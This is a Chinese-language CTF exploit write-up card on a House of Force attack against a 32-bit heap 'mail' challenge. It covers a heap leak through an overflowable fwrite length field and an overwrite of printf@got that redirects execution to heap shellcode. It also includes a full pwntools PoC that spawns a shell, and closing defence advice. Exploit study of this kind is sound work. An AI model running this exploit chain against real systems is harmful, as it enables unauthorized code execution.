---
id: binary-pwn-heap-house-of-force-topchunk-printf-got-heap-shellcode
title: gets 堆溢出改 top chunk size=0xffffffff 的 House of Force：用一次超大申请把 top 抬到 printf@got 附近，下一次 new 的 title 正好写到 printf@got 填堆上 shellcode 地址（NX 关闭）；同时溢出 mail 的 length 字段让 dump 的 fwrite 多打字节泄堆地址
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-force-topchunk-got-heap-shellcode
tags:
- pwn
- heap
- i386
- house-of-force
- top-chunk
- heap-overflow
- got-overwrite
- shellcode
- nx-disabled
- libc-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:42:52+08:00'
  notes: 已对照原文与截图(图16-18)核对：write_mail gets 溢出、dump 的 fwrite(mail+18,1,mail[17]) 泄堆、content 溢出改 top size=0xffffffff、House of Force 申请 fake_size=printf@got-top-72-16、next title 写 printf@got 为 shellcode 地址(NX off)；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-force-topchunk-printf-got-heap-shellcode/
draft: false
kb_aliases:
- House of Force 打 printf@got 填 shellcode
- top chunk size 0xffffffff 抬到 GOT
- gets 溢出 top chunk 任意分配
- fwrite 长度字段溢出 泄堆地址
- house of force top printf got shellcode
---

## 一句话结论

32 位「邮件」堆程序用 `gets` 读 title 和 content，后者会溢出到相邻的 top chunk 把 `size` 改成 `0xffffffff`；`new_mail(length)` 的长度又完全由用户输入决定 → House of Force：一次超大 `malloc` 把 top 从原位置挪到 `printf@got` 附近，下一次新建邮件时 `gets` 写入的 title 就落在 `printf@got` 上，把 shellcode 的堆地址写进去（NX 关闭、堆可执行，shellcode 已在第一封邮件的 title 里）→ 下一次 `printf` 调用跳 shellcode。泄地址靠同一邮件的 `fwrite(mail+18, 1, mail[17], stdout)`：`dump` 把 `mail[17]`（位于 title 溢出范围内的 length 字段）当长度——title 溢出把它改成 0x70，`fwrite` 就从 content 多打 0x70 字节带出堆指针。

## 原理

- **邮件块布局**（由 `write_mail` 反编译可见）：`v = new_mail(length)` 后 `v[0]` 是 next（root 链表头，`root = v`），`v[1]` 起是 title（`gets(v + 4)`），`v[17]`（偏移 0x44）是 length，`v[18]`（偏移 0x48）起是 content（`gets(v + 0x48)`）。两处 `gets` 都没有长度限制（堆溢出）。
- **dump 的泄地址**：`dump_mail()` 遍历链表打印，其中 `fwrite(mail + 18, 1u, mail[17], stdout)`——长度取 `mail[17]`。title 的 `gets` 从 +4 写到 +0x44 这个字段（0x40 字节 shellcode + padding 后再补 `p32(0x70)`），`mail[17]=0x70`，于是 `fwrite` 从 content 起多打 0x70 字节，把相邻堆元数据/堆指针带出来（`u32(recv(7)[3:])` 得 `leak_heap`）。
- **改 top chunk**：content 的 `gets(mail + 0x48)` 往后写：`"bbbb"*8 + p32(0) + p32(0xffffffff)`（原 exp 的 32 字节内容 + 0 + 0xffffffff）正好盖到 top chunk 的 `prev_size(0)`/`size(0xffffffff)`。top size 被改到接近 2^32 后，glibc 2.29 之前对 top size 没有合理性检查。
- **House of Force 定位 GOT**：`new_mail(length)` 的 length 就是 `malloc` 大小。设原 top 在 `top = leak_heap + 0xd8`，`fake_size = elf.got["printf"] − top − 72 − 16`；申请 `fake_size` 后，返回的 chunk 把 top 抬到 `printf@got − 16 + 4` 附近（原文：新 top 地址 = old top + 新 malloc chunk 大小，即 `printf@got − 16 + 4`）。
- **写 printf@got**：下一次 `new_mail(30)` 分配的块正好落在 `printf@got` 附近，然后 `gets(v + 4)` 的 title 写 `p32(shellcode_addr)` → 把 `printf@got` 改成 shellcode 地址。
- **shellcode 与可执行性**：第一封邮件的 title 里已放好 `asm(shellcraft.sh())`（`shellcode.ljust(0x40, "\x00") + p32(0x70)` 的前半是 shellcode）；`shellcode_addr = leak_heap + 4`（即该邮件 title 的地址）。NX 关闭，堆可执行，下一次 `printf` 调用（例如菜单打印）直接跳到堆上 shellcode。
- **没有 free**：程序没有 free，所以不走 UAF；漏掉的是「无 free、NX 关闭时，top 可改 + 申请大小可控」这条 House of Force 路线。

## 触发条件

- 存在无长度限制的堆写（如 `gets`）能溢出到 top chunk 的 size 字段；glibc 2.29 之前（或未打 top size 检查补丁）。
- 申请大小完全由用户输入控制（`new_mail(length)` 的 length 直接进 malloc）。
- 有办法拿到堆地址（本卡：`fwrite` 的长度来自可溢出的 length 字段 → 多打带出堆指针）；NX 关闭/堆可执行、有可放 shellcode 的堆缓冲（如 title）。
- 目标 GOT（如 printf@got）为 Partial RELRO 可写、No PIE（地址固定）。
- 触发 `printf` 的调用在覆盖后还会发生（菜单循环即满足）。

## 利用步骤

1. 新建邮件：`length=32`，title = `shellcode.ljust(0x40,"\0") + p32(0x70)`（把 shellcode 放进 title，同时把 length 字段改成 0x70）；content = `"aaaa"`。
2. 新建第二封邮件：`length=32`，title=`"bbbb"`，content=`"bbbb"*8 + p32(0) + p32(0xffffffff)`（溢出到 top chunk 把 size 改 0xffffffff）。
3. 选 dump（action 2）：`fwrite` 按 0x70 打 content，从回显里抠出堆指针 `leak_heap`。
4. `shellcode_addr = leak_heap + 4`；`top = leak_heap + 0xd8`；`fake_size = elf.got["printf"] − top − 72 − 16`。
5. 新建邮件 `length=fake_size`（title/content 随便填），把 top 抬到 printf@got 附近。
6. 新建邮件 `length=30`，title 发 `p32(shellcode_addr)`（`gets(v+4)` 写到 printf@got）→ printf@got = shellcode 地址。
7. 任意后续 printf 调用 → 跳到堆上 shellcode → shell。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
p = process('./chall')                   # 原题远程地址略
elf = ELF('./chall')

def write_mail(length, title, content):
    p.recvuntil(b"Action: "); p.sendline(b"1")
    p.recvuntil(b"Content Length: "); p.sendline(str(length).encode())
    p.recvuntil(b"Title: "); p.sendline(title)
    p.recvuntil(b"Content: "); p.sendline(content)

shellcode = asm(shellcraft.sh())         # 原 exp 注：length is 44
write_mail(32, shellcode.ljust(0x40, b"\x00") + p32(0x70), b"aaaa")     # 泄堆 + 存 shellcode
write_mail(32, b"bbbb", b"bbbb"*8 + p32(0) + p32(0xffffffff))           # 溢出 top.size = 0xffffffff

p.sendlineafter(b"Action: ", b"2")       # dump
p.recvuntil(b"\x71")
leak_heap = u32(p.recv(7)[3:])

shellcode_addr = leak_heap + 4
top = leak_heap + 0xd8
fake_size = elf.got["printf"] - top - 72 - 16

write_mail(fake_size, b"aaaa", b"bbbb")  # House of Force: top -> printf@got 附近
# 下一封邮件 new(30) 的 title 位置正好是 printf@got
p.sendline(b'1'); p.sendlineafter(b'Length: ', b'30'); p.sendlineafter(b'Title: ', p32(shellcode_addr))
p.interactive()
```

说明：`leak_heap + 4`、`leak_heap + 0xd8`、`− 72 − 16` 是原 exp 实测的布局常量（依赖该程序的 `new_mail` 块布局），换程序要按 `printf` 调用处 gdb 校准；`\x71` 是 dump 输出里锚定的字节；`write_mail` 中的交互字符串以原程序菜单为准。原 exp 里最后一步 `sla(p,'Action: ','1')` 后按 `Length:`、`Title:` 依次发送。

## 变体与关联

- **House of Force 同族**：[[binary-pwn-heap-house-of-force-topchunk-to-malloc-hook]]（经典打 __malloc_hook）、[[binary-pwn-heap-house-of-force-negative-request-heap-start-pointer-table]]、[[binary-pwn-heap-house-of-force-negative-alloc-tcache-header-poison-malloc-hook]]、[[binary-pwn-heap-single-null-byte-top-pointer-house-of-force-bss-got]]。
- **溢出 top size 的其他玩法**：[[binary-pwn-heap-house-of-orange-topchunk-fsop-io-list-all-system]]（House of Orange）、[[binary-pwn-heap-topchunk-exhaustion-malloc-consolidate-fastbin-unsorted-libc-leak]]。
- **fwrite/FILE 长度泄露**：[[binary-pwn-heap-iofile-buffer-ptr-fwrite-fread-arbitrary-rw]]。
- **变体**：如果 NX 开着，House of Force 打到 stdout/FILE 或 __malloc_hook；如果 top size 检查存在（glibc ≥2.29）需先绕过该检查或改用 House of Orange。

## 检测与防御

- **代码**：绝不用 `gets`；所有输入用带长度上限的 `fgets`/`read` 并按缓冲大小截断；结构体的 length 字段不要放在可被溢出覆盖的位置或做了校验也不能只信它。
- **构建**：开启 NX（堆不可执行）、Full RELRO（GOT 只读）、PIE、glibc 升级到带 top size 检查的版本（≥2.29）。
- **审计/检测**：搜 `gets(`、`malloc(user_length)`、`fwrite(..., 字段长度, ...)`；运行时监控 top chunk size 突变（0xffffffff）与超大 malloc 申请。
